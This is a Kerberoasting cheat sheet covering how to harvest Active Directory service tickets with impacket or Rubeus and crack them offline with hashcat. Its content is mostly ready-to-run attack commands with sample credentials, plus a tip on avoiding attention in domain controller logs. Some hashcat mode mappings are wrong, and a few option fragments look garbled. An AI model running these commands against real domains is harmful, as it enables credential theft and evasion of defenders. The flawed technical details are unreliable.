# Introduction
+ Kerberoasting is an Active Directory technique — request a service TGS ticket for every account with a SPN and crack the password offline.
+ Any domain user can request TGS tickets, so no special privileges are needed — only weak service account passwords.
+ Classic workflow: impacket `GetUserSPNs.py` (or Rubeus) to harvest tickets, then `tgsrepcrack.py` or hashcat `-m 13100` to break them.

# Commands
1. **Harvest all TGS tickets with impacket (Linux side):**
```bash
$ impacket-GetUserSPNs 'CORP/user:Passw0rd!' -dc-ip 192.168.1.5 -request
```
+ `-request` pulls the tickets immediately; `-outputfile kerberoast.txt` writes hashcat-ready lines.

2. **Crack the extracted tickets with tgsrepcrack.py (original Kerberoast toolkit):**
```bash
$ python3 tgsrepcrack.py wordlist.txt ticket.kirbi
```
+ part of the original `kerberoast` repo (git clone github.com/nidem/kerberoast).

3. **Convert .kirbi tickets to hashcat format when needed:**
```bash
$ python3 extract-users.py tickets.kirbi
$ kirbi2john.py ticket.kirbi > tgs.hash
```

4. **Crack with hashcat — mode 13100 (Kerberos 5 TGS-REP etype 23):**
```bash
$ hashcat -m 13100 -a 0 tgs.hash /usr/share/wordlists/rockyou.txt
```
+ use `-m 19600` for RC4 etype 23 in some builds, `-m 19700`/`-m 13100` variants for AES (etype 17/18).

5. **Just list SPNs without requesting tickets:**
```bash
$ impacket-GetUserSPNs 'CORP/user:Passw0rd!' -dc-ip 192.168.1.5
```

6. **Windows alternative — Rubeus does the harvest in one line (see rubeus.md):**
```bash
PS> Rubeus.exe kerberoast /outfile:hashes.txt /nowrap
```

## Options
+ *-request*                : ask the DC for the actual TGS tickets (otherwise only lists SPNs).
+ *-outputfile*             : write the extractable hashes to a file for hashcat.
+ *-usersfile*              : target a specific list of usernames instead of all SPN accounts.
+ *-hashes* / *-k*          : use NTLM hash or Kerberos auth for the initial bind.
+ *-dc-ip*                  : IP of the Domain Controller to query.

## Notes
+ On Kali: impacket and hashcat install with `apt install python3-impacket hashcat`; the original kerberoast scripts come from git (github.com/nidem/kerberoast or pypi mirrors).
+ On Arch: `pip install impacket` and hashcat from the main repo; kirbi2john.py and tgsrepcrack.py are in the impacket/kerberoast repos — install via AUR or git clone.
+ `-op "service account"` passwords are often weak and reused — cracking one often yields extra access.
+ Prefer AES-enabled targets? Use `hashcat -m 19700` (etype 17/18) after pulling those tickets.
+ Great to test with `--usersfile` to avoid burning tickets for every account and drawing too much attention in DC logs.
